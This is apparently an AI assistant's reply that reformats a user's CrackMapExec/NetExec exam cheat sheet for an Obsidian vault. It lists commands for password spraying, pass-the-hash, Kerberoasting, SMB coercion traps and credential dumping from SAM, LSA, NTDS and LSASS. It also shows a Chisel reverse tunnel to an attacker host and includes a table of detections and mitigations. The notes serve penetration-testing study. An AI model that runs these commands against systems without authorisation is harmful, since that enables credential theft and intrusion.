This is an excellent draft! It looks like you've already got a fantastic foundation for NetExec/CrackMapExec. To make it perfectly consistent with the rest of your Obsidian vault, I have adapted it into our **standardized "Best of Both Worlds" template**. 

I kept **every single command, table, and pro-tip** you provided, but I restructured it to include the **Exam Mental Model, Defensive Perspective, and Practice Checklist** so it matches the exact format of your other cheat sheets.

Here is the finalized, vault-ready version:

---

```markdown
tags:
  - cpts
  - penetration-testing
  - active-directory
  - crackmapexec
  - netexec
  - lateral-movement
date: "2026-09-23"
status: complete
difficulty: master

# 🗡️ Master CrackMapExec / NetExec (CME/NXC)

> [!ABSTRACT] Objective
> A comprehensive, quick-reference guide for enumerating, exploiting, and post-exploiting Windows and Active Directory environments using CrackMapExec (CME) or its actively maintained fork, NetExec (NXC).

> [!CAUTION] Rule
> **⚠️ Always use `nxc` if available.** NetExec is the actively maintained fork of CME. It fixes many bugs, supports newer protocols, and the syntax is 100% identical. 

---

## 📋 Overview

CrackMapExec (and NetExec) is the "Swiss Army Knife" for Windows and Active Directory penetration testing. It allows you to simultaneously enumerate, authenticate, and execute commands across entire subnets. It is heavily relied upon for lateral movement, credential spraying, and extracting secrets (SAM, LSA, NTDS.dit) once administrative access is gained.

---

## 🔍 Phase 1: Discovery & Enumeration

### Core Syntax & Authentication
```bash
# Basic Structure
cme <protocol> <target> -u <user> -p <password>
cme <protocol> <target> -u <user> -H <NTLM_hash>
```

| Scenario | Command Example |
|---|---|
| **Anonymous / Null Session** | `cme smb <target> -u '' -p ''` |
| **Domain Auth** | `cme smb <target> -u <user> -p '<pass>'` |
| **Local Auth** | `cme smb <target> -u <user> -p '<pass>' --local-auth` |
| **Pass-the-Hash (PtH)** | `cme smb <target> -u <user> -H <NTLM_HASH>` |
| **Kerberos (Requires FQDN)** | `cme smb <target> -u <user> -p '<pass>' -k` |
| **Kerberos (CCache)** | `cme smb <target> --use-kcache` |
| **Kerberos (AES Keys)** | `cme smb <target> -u <user> --aesKey <AES_128/AES_256>` |

### Essential Global Flags
| Flag | Description |
|---|---|
| `--continue-on-success` | Keeps spraying/enumerating even after finding a valid credential. |
| `--no-bruteforce` | **Crucial:** When `-u` and `-p` are both files, maps User 1 → Pass 1. Prevents lockouts. |
| `--local-auth` | Forces authentication against the local SAM database, not the domain. |
| `--exec-method <METHOD>` | Command execution method (default: `wmiexec`. Options: `smbexec`, `atexec`). |
| `--amsi-bypass <FILE>` | Loads a custom AMSI bypass script before executing PowerShell. |

### Protocol-Specific Enumeration
```bash
# SMB Enumeration
cme smb <target> -u <user> -p '<pass>' --shares          # Enumerate share permissions
cme smb <target> -u <user> -p '<pass>' --sessions        # Enumerate active network sessions (Admin req)
cme smb <target> -u <user> -p '<pass>' --loggedon-users  # Enumerate interactively logged-on users
cme smb <target> -u <user> -p '<pass>' --rid-brute 5000  # Brute-force RIDs to find hidden users
cme smb <target> -u <user> -p '<pass>' --pass-pol        # Enumerate domain password policy

# LDAP Enumeration (Requires FQDN in /etc/hosts!)
cme ldap <fqdn> -u <user> -p '<pass>' --password-not-required   # Find PASSWD_NOTREQD users
cme ldap <fqdn> -u <user> -p '<pass>' --trusted-for-delegation  # Find Unconstrained Delegation
cme ldap <fqdn> -u <user> -p '<pass>' --admin-count             # Find Protected Group members
cme ldap <fqdn> -u <user> -p '<pass>' --gmsa                    # Enumerate gMSA passwords

# RDP Enumeration
cme rdp <target> -u <user> -p '<pass>' --nla-screenshot  # Screenshot login prompt if NLA disabled
cme rdp <target> -u <user> -p '<pass>' --screenshot      # Screenshot desktop if auth succeeds
```

### Vulnerability Scanning Modules
```bash
cme smb <target> -M zerologon       # CVE-2020-1472 (Zerologon)
cme smb <target> -M petitpotam      # MS-EFSRPC (PrinterBug abuse)
cme smb <target> -M ms17-010        # EternalBlue
cme smb <target> -u <user> -p '<pass>' -M nopac        # CVE-2021-42278/42287 (noPAC)
cme smb <target> -u <user> -p '<pass>' -M dfscoerce    # DFSCoerce
cme smb <target> -u <user> -p '<pass>' -M shadowcoerce # ShadowCoerce
```

---

## 💥 Phase 2: Exploitation & Credential Harvesting

### Roasting Attacks
```bash
# ASREPRoast (Users without Kerberos Pre-Auth)
cme ldap <fqdn> -u <user> -p '<pass>' --asreproast asrep.out
hashcat -m 18200 asrep.out /usr/share/wordlists/rockyou.txt --force

# Kerberoasting (Users with SPNs)
cme ldap <fqdn> -u <user> -p '<pass>' --kerberoasting kerb.out
hashcat -m 13100 kerb.out /usr/share/wordlists/rockyou.txt --force
```

### Stealing Hashes (Forced Authentication / Coercion)
```bash
# 1. Deploy Slinky (.lnk) trap in writable shares
cme smb <target> -u <user> -p '<pass>' -M slinky -o SERVER=<YOUR_IP> NAME=important

# 2. Deploy Drop-SC (.searchConnector-ms) trap
cme smb <target> -u <user> -p '<pass>' -M drop-sc -o URL=\\\\<YOUR_IP>\\secret SHARE=IT FILENAME=secret

# 3. Listen with Responder
sudo responder -I tun0

# 4. CLEANUP (Crucial for OPSEC)
cme smb <target> -u <user> -p '<pass>' -M slinky -o NAME=important CLEANUP=YES
cme smb <target> -u <user> -p '<pass>' -M drop-sc -o CLEANUP=True FILENAME=secret
```

### Remote Command Execution
```bash
cme smb <target> -u <user> -p '<pass>' -x "whoami"        # CMD via SMB
cme smb <target> -u <user> -p '<pass>' -X "Get-Process"   # PowerShell via SMB
cme winrm <target> -u <user> -p '<pass>' -x "whoami"      # CMD via WinRM
cme ssh <target> -u <user> --key-file ~/.ssh/id_rsa -x "id" # SSH via Private Key
```

### Extracting Secrets (Requires Admin/SYSTEM)
```bash
cme smb <target> -u <user> -p '<pass>' --sam       # Dump local SAM database
cme smb <target> -u <user> -p '<pass>' --lsa       # Dump LSA secrets
cme smb <target> -u <user> -p '<pass>' --ntds      # Dump NTDS.dit via DRSUAPI (DC only)
cme smb <target> -u <user> -p '<pass>' --ntds vss  # Dump NTDS.dit via VSS shadow copy

# LSASS Memory Dumping Modules
cme smb <target> -u <user> -p '<pass>' -M lsassy      # Dump LSASS via lsassy
cme smb <target> -u <user> -p '<pass>' -M procdump    # Dump LSASS via procdump
cme smb <target> -u <user> -p '<pass>' -M nanodump    # Dump LSASS via nanodump (Evasive)
```

---

## 🧠 Phase 3: Post-Exploitation, Pivoting & Cleanup

### File Operations & Spidering
```bash
# Manual File Transfer
cme smb <target> -u <user> -p '<pass>' --share <share> --get-file <remote> <local>
cme smb <target> -u <user> -p '<pass>' --share <share> --put-file <local> <remote>

# Automated Spidering
cme smb <target> -u <user> -p '<pass>' --spider <share> --pattern "txt"
cme smb <target> -u <user> -p '<pass>' --spider <share> --content --regex "password|secret"

# Spider Plus: Map all shares/files to JSON
cme smb <target> -u <user> -p '<pass>' -M spider_plus -o EXCLUDE_DIR=IPC$,print$,NETLOGON,SYSVOL
```

### Pivoting: Proxychains & Chisel via CME
```bash
# 1. Attack Host: Start Chisel Server
chisel server --reverse

# 2. Target Host: Upload and run Chisel Client (via CME execution)
cme smb <target> -u <user> -p '<pass>' -x "C:\Windows\Temp\chisel.exe client <ATTACK_IP>:8080 R:socks"

# 3. Attack Host: Use Proxychains to reach internal networks
sudo proxychains4 -q cme smb <INTERNAL_IP> -u <user> -p '<pass>' --shares
```

### CMEDB (Database Management)
```text
# Access database: cmedb
> workspace <name>                # Switch workspace
> proto smb                       # Access SMB protocol DB
> creds                           # Display all plaintext and hash credentials
> creds plaintext                 # Display only plaintext
> hosts                           # Display all enumerated computers
> shares                          # Display enumerated share information
> export creds detailed out.txt   # Export credentials to file
```

### Output Colors & Exporting
| Color / Symbol | Meaning |
|---|---|
| 🟢 **Green `[+]`** | Valid username and password/hash. |
| 🔴 **Red `[-]`** | Invalid username or password/hash (`STATUS_LOGON_FAILURE`). |
| 🟣 **Magenta `[-]`** | Valid creds, but blocked (e.g., `STATUS_PASSWORD_MUST_CHANGE`). |
| 🟡 **`(Pwn3d!)`** | You are a local administrator or have high privileges. |

```bash
# Native JSON export (requires formatting for jq)
cme smb <target> -u <user> -p '<pass>' --pass-pol --export $(pwd)/output.txt
sed -i "s/'/\"/g" output.txt && cat output.txt | jq
```

---

## 🗺️ Exam Mental Model

```text
NetExec / CME Workflow
 ├── 1. Recon & Sweep ➔ cme smb <subnet> -u '' -p '' (Find live hosts & Null sessions)
 ├── 2. Spray & Auth  ➔ cme smb <subnet> -u users.txt -p pass.txt --no-bruteforce
 ├── 3. Enum & Loot   ➔ --shares, --rid-brute, --asreproast, -M spider_plus
 ├── 4. Exploit & Exec➔ -x "whoami", -M zerologon, -M slinky (Coercion)
 └── 5. Dump & Pivot  ➔ --sam, --lsa, --ntds, -M lsassy ➔ Chisel pivot via -x
```

---

## 🛡️ Defensive Perspective

| Attack Vector | Detection (Logs/EDR) | Mitigation |
|---|---|---|
| **Password Spraying** | Event ID 4625 (Multiple failed logons from single IP), 4771 (Kerberos pre-auth failure). | Implement account lockout policies, use MFA, monitor for low-and-slow sprays. |
| **Secrets Dumping (NTDS/SAM)** | Event ID 4662 (Directory Replication), EDR alerting on `lsass.exe` memory access. | Restrict "Replicating Directory Changes" rights, enable Credential Guard, use EDR. |
| **Forced Auth (Slinky/Drop-SC)** | Unexpected `.lnk` or `.searchConnector-ms` files created in SMB shares. | Restrict write access to SMB shares, monitor for mass file creation, block outbound SMB. |
| **Remote Execution (-x / -X)** | Event ID 4688 (Process creation via `wmiprvse.exe`, `smbexec` services). | Restrict local admin rights, limit WMI/WinRM access to jump hosts, use EPA. |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. **LDAP Requires FQDN:** Commands like `--asreproast`, `--kerberoasting`, and LDAP enumeration will fail with an IP address. Always add the Domain Controller's FQDN to your `/etc/hosts` file.
> 2. **`--no-bruteforce` is Mandatory:** When spraying with a `users.txt` and `passwords.txt` file, always use `--no-bruteforce`. Otherwise, CME will test *every* user against *every* password, locking out the entire domain.
> 3. **Clean Up Your Traps:** Modules like `slinky` and `drop-sc` write files to disk to force authentication. If you don't use the `CLEANUP=YES` flag, you leave massive IOCs for the Blue Team (and proctors).
> 4. **Relaying Requires No Signing:** If you capture hashes via Responder/CME traps, you can only relay them (`ntlmrelayx`) to targets that have **SMB Signing Disabled**. Always run `cme smb <subnet> --gen-relay-list targets.txt` first.

---

## 🔗 Related Topics
- [[Active Directory Enumeration]]
- [[Pass the Hash / Pass the Ticket]]
- [[Pivoting and Tunneling]]
- [[LLMNR/NBT-NS Poisoning]]

---

## 🧪 Practice
- [ ] Perform a password spray across a /24 subnet using `--no-bruteforce` and `--continue-on-success` to map out valid credentials without locking accounts.
- [ ] Use the `slinky` module to plant an `.lnk` file in a writable share, capture the NTLMv2 hash with Responder, and crack it.
- [ ] Authenticate to a Domain Controller using Pass-the-Hash and dump the `NTDS.dit` file using the `--ntds vss` flag.
- [ ] Use CME to execute a Chisel client on a remote Windows host (`-x`) to establish a SOCKS5 reverse tunnel back to your attack machine.
- [ ] Navigate `cmedb`, export all harvested credentials to a JSON file, and format it using `jq`.
```